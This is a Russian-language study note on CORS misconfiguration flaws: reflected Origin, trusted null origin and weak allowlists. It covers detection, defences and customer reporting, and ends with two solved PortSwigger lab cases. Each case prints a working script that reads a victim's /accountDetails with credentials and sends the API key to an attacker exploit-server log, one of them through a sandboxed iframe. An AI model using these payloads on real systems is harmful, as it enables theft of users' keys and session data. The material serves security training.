## 1. Что такое CORS и суть

- **Что такое CORS:** Механизм управления кросс-доменными запросами через HTTP-заголовки ответа (`Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`), позволяющий выборочно ослаблять стандартное ограничение браузера Same-Origin Policy (SOP).
  **↕**
- **Суть:** По умолчанию SOP не даёт скрипту с одного источника читать ответы с другого источника, но если сервер отражает произвольный `Origin` или доверяет `null` в `Access-Control-Allow-Origin` при включённом `Access-Control-Allow-Credentials: true`, внешний сайт может сделать запрос с куками жертвы и прочитать чувствительные данные из ответа (например, API-ключ или токен).

> [!info]- Названия и термины (фоном)
> **Same-Origin Policy (SOP)** — политика безопасности браузера, ограничивающая взаимодействие и чтение кросс-доменных данных между разными источниками (`схема + хост + порт`).
>
> **Origin** — источник запроса/страницы, который браузер передаёт в заголовке `Origin` при кросс-доменных запросах.
>
> **Access-Control-Allow-Origin (ACAO)** — заголовок ответа сервера, указывающий, какому источнику разрешён доступ к ответу со стороны кросс-доменного скрипта.
>
> **Access-Control-Allow-Credentials (ACAC)** — заголовок ответа (`true`), разрешающий браузеру отправлять учётные данные (например, cookies) в кросс-доменном запросе и передавать ответ скрипту при совместимой политике.
>
> **Origin: null** — значение источника, которое браузер может присылать в особых случаях (кросс-доменные редиректы, протокол `file:`, сериализованные данные или изолированные песочницы/фреймы вроде `sandbox` / `srcdoc`).
>
> **Белый список Origin (whitelist) и кривые проверки** — проверка входящего `Origin` по списку разрешённых доменов; ошибки возникают при сравнении только по префиксу/суффиксу или неточных регулярных выражениях (например, пропускают `hackersnormal-website.com` или `normal-website.com.evil-user.net`).

---

## 2. Как устроена и суть механики

- **Механика:** Браузер при кросс-доменном запросе (`XMLHttpRequest` или `fetch` с передачей учётных данных вроде `withCredentials = true` / `credentials: 'include'`) отправляет заголовок `Origin` и куки целевого домена, а затем смотрит на заголовки ответа. Если сервер разрешает чтение ответа для присланного `Origin` (в том числе при отражении любого `Origin` или доверии `null`) вместе с `Access-Control-Allow-Credentials: true`, код на стороне атакующего получает доступ к содержимому ответа.

> [!info]- 2.1 Краткие сценарии
> - **Слепое отражение `Origin`:** сервер берёт `Origin` из запроса и подставляет его в `Access-Control-Allow-Origin` при `Access-Control-Allow-Credentials: true`, позволяя скрипту с сайта атакующего прочитать закрытые данные жертвы (например, `/accountDetails` с API-ключом).
>
> - **Ошибки разбора и шаблонов `Origin`:** проверка разрешённого домена идёт по части строки или кривому регулярному выражению, из-за чего поддомен или домен с похожим именем обходит фильтр.
>
> - **Доверие `Origin: null`:** сервер разрешает `Access-Control-Allow-Origin: null` при `Access-Control-Allow-Credentials: true`, а скрипт запускается из изолированного контекста (`<iframe sandbox="..." srcdoc="...">`), чтобы отправить запрос с `Origin: null` и утащить ответ.
>
> - **Внутренняя сеть / интранет и соседние источники:** внутренние сервисы на приватных IP иногда слабее защищены и доверяют определённым источникам или запросам из браузера пользователя внутри сети.

> [!info]- 2.2 Условия и ограничения
> - **Сработает, если:** эндпоинт отдаёт чувствительные данные в ответ на кросс-доменный запрос, сервер выставляет `Access-Control-Allow-Credentials: true` и разрешает `Origin` атакующего (через отражение, кривую проверку белого списка или доверие `null`).
>
> - **Упрётся в стену, если:** не выставлен `Access-Control-Allow-Credentials: true` (для авторизованных кук и закрытых данных), сервер строго сверяет `Origin` по точному белому списку, не доверяет `null` или эндпоинт вообще не отдаёт закрытые данные без жёсткой проверки.

---

## 3. Где и как искать

- **Запросы к эндпоинтам с личными данными в DevTools (`F12`):** открыть `Network` (фильтр `Fetch/XHR`), зайти в аккаунт или раздел профиля и посмотреть запросы вроде `/accountDetails`, которые подтягивают данные пользователя, ключи или токены.
  **↕**
- **Заголовки ответа CORS:** проверить наличие и значения `Access-Control-Allow-Origin` и `Access-Control-Allow-Credentials` на запросах к чувствительным ручкам, а также посмотреть реакцию сервера при подстановке своего `Origin` или `Origin: null`.
  **↕**
- **Логика проверки доменов и редиректы/песочницы:** обратить внимание на похожие домены/поддомены при проверке белого списка и на сценарии, где браузер может отдать `Origin: null` (например, изолированные `sandbox`-фреймы или редиректы).

---

## 4. Базовая проверка

- **Проверка заголовков и отражения `Origin`:** авторизоваться в приложении, открыть страницу с чувствительными данными (например, личный кабинет с API-ключом), посмотреть в `Network` запрос к эндпоинту данных и проверить заголовки `Access-Control-Allow-Credentials: true` и поведение `Access-Control-Allow-Origin`.
- **Проверка на своём домене / `Exploit Server`:** разместить тестовый скрипт (`XMLHttpRequest` или `fetch` с передачей credentials) на `Exploit Server`, перенаправить полученный ответ в `/log?key=...` через `encodeURIComponent(this.responseText)`, проверить на себе через `View exploit` и посмотреть результат в `Access log`.
- **Проверка `Origin: null`:** если сервер доверяет `null`, завернуть запрос в `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="...">`, чтобы запрос ушёл с `Origin: null`, и проверить, приходит ли ответ в лог.

> [!info]- Почему это могло не сработать
> - **Нет `Access-Control-Allow-Credentials: true`:** без этого заголовка браузер не отдаст скрипту ответ с учётными данными/куками для закрытых ресурсов.
>
> - **Строгий белый список `Origin`:** сервер проверяет источник точно или отклоняет чужие домены и `null`.
>
> - **Не переданы учётные данные в запросе:** забыли указать `req.withCredentials = true` в `XMLHttpRequest` или `credentials: 'include'` в `fetch`.
>
> - **Не сохранён код на `Exploit Server`:** не нажали `Store` перед проверкой или отправкой жертве, либо не дождались перехода жертвы по ссылке (`Deliver exploit to victim`).
>
> - **Не очищено URL-кодирование при разборе лога:** в `Access log` данные приходят в URL-кодированном виде (например, `%22`, `%3A`), поэтому ключ нужно аккуратно вытащить без лишних символов кодирования и кавычек.

---

## 5. Эксплуатация / Раскрутка (Impact)

- **Чтение закрытых данных жертвы:** вредоносный сайт заставляет браузер авторизованного пользователя сделать запрос к уязвимому эндпоинту и читает ответ с личными данными, API-ключами или токенами.
- **Перехват привилегированного доступа:** если под удар попадает аккаунт администратора (например, через доставку эксплойта симулированной жертве в лабе), из лога можно вытащить его API-ключ и использовать дальше по задаче.
- **Обход ограничений через `null` или слабые проверки доменов:** доверие к `Origin: null` или ошибки в проверке белого списка позволяют обойти прямую блокировку чужих источников и всё равно прочитать данные.

---

## 6. Защита и исправление

- **Строгий белый список `Origin` без отражения в лоб:** не подставлять произвольный заголовок `Origin` напрямую в `Access-Control-Allow-Origin`; проверять источник по жёсткому списку доверенных доменов с точным сравнением (без кривых регекспов и проверок только по части строки).
- **Отказ от доверия `Origin: null` и небезопасных сочетаний:** не добавлять `null` в белый список `Access-Control-Allow-Origin` (особенно в связке с `Access-Control-Allow-Credentials: true`) и не полагаться на маски/особенности внутренней сети как на единственную защиту.
- **Серверная защита поверх CORS:** помнить, что CORS управляет только поведением браузера и не заменяет аутентификацию, управление сессиями и проверку прав на стороне сервера.

> [!info]- Артефакты
> - **Заголовки HTTP-ответов:** `Access-Control-Allow-Credentials: true` в сочетании с отражённым `Origin`, разрешённым `null` или слишком широким/ошибочно проверенным источником в `Access-Control-Allow-Origin`.
>
> - **Кросс-доменные запросы и логи сервера:** запросы с внешнего источника или изолированного `<iframe>` (`sandbox` / `srcdoc`) к эндпоинтам с чувствительными данными и записи в логах вида `/log?key=...` с содержимым ответа.
>
> - **Извлечённые данные:** утечка значений из ответа (например, полей пользователя или API-ключа) в логах сервера атакующего.

---

## 7. Заказчики и прод

- **Неразрушающий PoC:** для подтверждения уязвимости достаточно показать на тестовом аккаунте или контролируемом примере возможность кросс-доменного чтения ответа при уязвимой конфигурации CORS, без выгрузки чужих рабочих данных или реальных секретов.
- **Описание риска для заказчика:** объяснять через риск утечки чувствительных данных из сессии пользователя — посторонний сайт может заставить браузер пользователя запросить защищённые данные и прочитать их ответ, если сервер неверно настраивает `Origin` и учётные данные.
- **Стандарты и классификации (на вырост):** полезно сопоставлять проблему с **CWE-942** (Permissive Cross-domain Policy with Untrusted Domains) и учитывать при аудите настроек CORS, защиты API и изоляции источников.

---

## 8. Решённые взломы (кейсы)

> [!info]- Кейс 1: Базовое отражение `Origin` и кража API-ключа (`/accountDetails`)
> - **Суть:** сервер отражает заголовок `Origin` в `Access-Control-Allow-Origin` при `Access-Control-Allow-Credentials: true`, позволяя скрипту с внешнего сайта прочитать ответ с API-ключом жертвы.
>
> - **Шаги:**
>   - Войти в лабу под `wiener:peter`, открыть страницу аккаунта и в `F12 -> Network` (`Fetch/XHR`) посмотреть запрос к `/accountDetails` и заголовки ответа (`Access-Control-Allow-Credentials: true` и отражение `Origin`).
>   - Вставить в `Body` на `Exploit Server` скрипт с `XMLHttpRequest` к `/accountDetails` вашего инстанса лабы и флагом `req.withCredentials = true`.
>   - В обработчике `reqListener` перенаправить браузер на `/log?key=` + `encodeURIComponent(this.responseText)`, нажать `Store` и проверить работу через `View exploit`.
>   - Нажать `Deliver exploit to victim`, открыть `Access log`, найти запрос от `Mozilla/5.0 (Victim)` с `administrator`, достать значение `apikey` и отправить через `Submit solution`.
>
> - **Скрипт:**
>   `<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('GET', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); function reqListener() { location = '/log?key=' + encodeURIComponent(this.responseText); };</script>`
>
> - **Пруфы:** `Screenshot (2303).png`, скриншоты `Access log`, консоли с `fetch('/accountDetails', { credentials: 'include' })` и редактора `Exploit Server`[cite: 8]

> [!info]- Кейс 2: Доверие `Origin: null` через `sandbox`-фрейм (`/accountDetails`)
> - **Суть:** сервер доверяет `Origin: null` в `Access-Control-Allow-Origin` при `Access-Control-Allow-Credentials: true`, а изолированный `<iframe>` с `sandbox` и `srcdoc` отправляет запрос с `Origin: null` и читает ответ с API-ключом.
>
> - **Шаги:**
>   - Войти под `wiener:peter`, открыть аккаунт и в `F12 -> Network` (`Fetch/XHR`) убедиться в наличии `Access-Control-Allow-Credentials: true` и доверии `null` для `/accountDetails`.
>   - Поместить в `Body` на `Exploit Server` элемент `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="...">` со скриптом `XMLHttpRequest` к `/accountDetails` и `req.withCredentials = true`.
>   - Направить ответ через `location = '/log?key=' + encodeURIComponent(this.responseText)`, нажать `Store`, проверить через `View exploit` и отправить жертве через `Deliver exploit to victim`.
>   - В `Access log` найти запрос от `Mozilla/5.0 (Victim)` с `administrator`, вытащить чистый ключ без `%22` и кавычек и сдать через `Submit solution`.
>
> - **Скрипт:**
>   `<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('GET', 'https://YOUR-LAB-ID.web-security-academy.net/accountDetails', true); req.withCredentials = true; req.send(); function reqListener() { location = '/log?key=' + encodeURIComponent(this.responseText); };</script>"></iframe>`
>
> - **Пруфы:** конспект по `CORS vulnerability with trusted null origin` из материалов по теме[cite: 8]

---

## Специальное дополнение

### Инструменты

- **Инструменты разработчика в браузере (`F12 -> Network` / `Console`):** удобны, чтобы быстро увидеть кросс-доменные запросы (`Fetch/XHR`), заголовки ответа (`Access-Control-Allow-Origin`, `Access-Control-Allow-Credentials`) и проверить поведение запроса с передачей credentials.
- **Burp Suite:** полезен для детального просмотра HTTP-запросов и ответов, подстановки разных значений `Origin` или `null` и анализа правил обработки заголовков сервером.
- **OWASP ZAP:** ещё один прокси-инструмент для проверки трафика и заголовков ответов, когда хочется сверить поведение с другого инструмента.

### Ссылки на внешние ресурсы

- [PortSwigger Web Security Academy — CORS](https://portswigger.net/web-security/cors) — подробные разборы уязвимостей CORS (отражение `Origin`, ошибки разбора белого списка, `Origin: null`, интранет) и практические лаборатории.
- [MDN Web Docs — Cross-Origin Resource Sharing (CORS)](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS) — справочник по механике CORS и заголовкам `Access-Control-Allow-Origin` и `Access-Control-Allow-Credentials`.
- [MDN Web Docs — Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Defenses/Same-origin_policy) — базовая документация по политике одного источника (SOP) и границам безопасности браузера.
- [OWASP Cheat Sheet Series — HTML5 Security Cheat Sheet: Cross Origin Resource Sharing](https://cheatsheetseries.owasp.org/cheatsheets/HTML5_Security_Cheat_Sheet.html#cross-origin-resource-sharing) — практические рекомендации по настройке и проверке CORS.

## [[План]]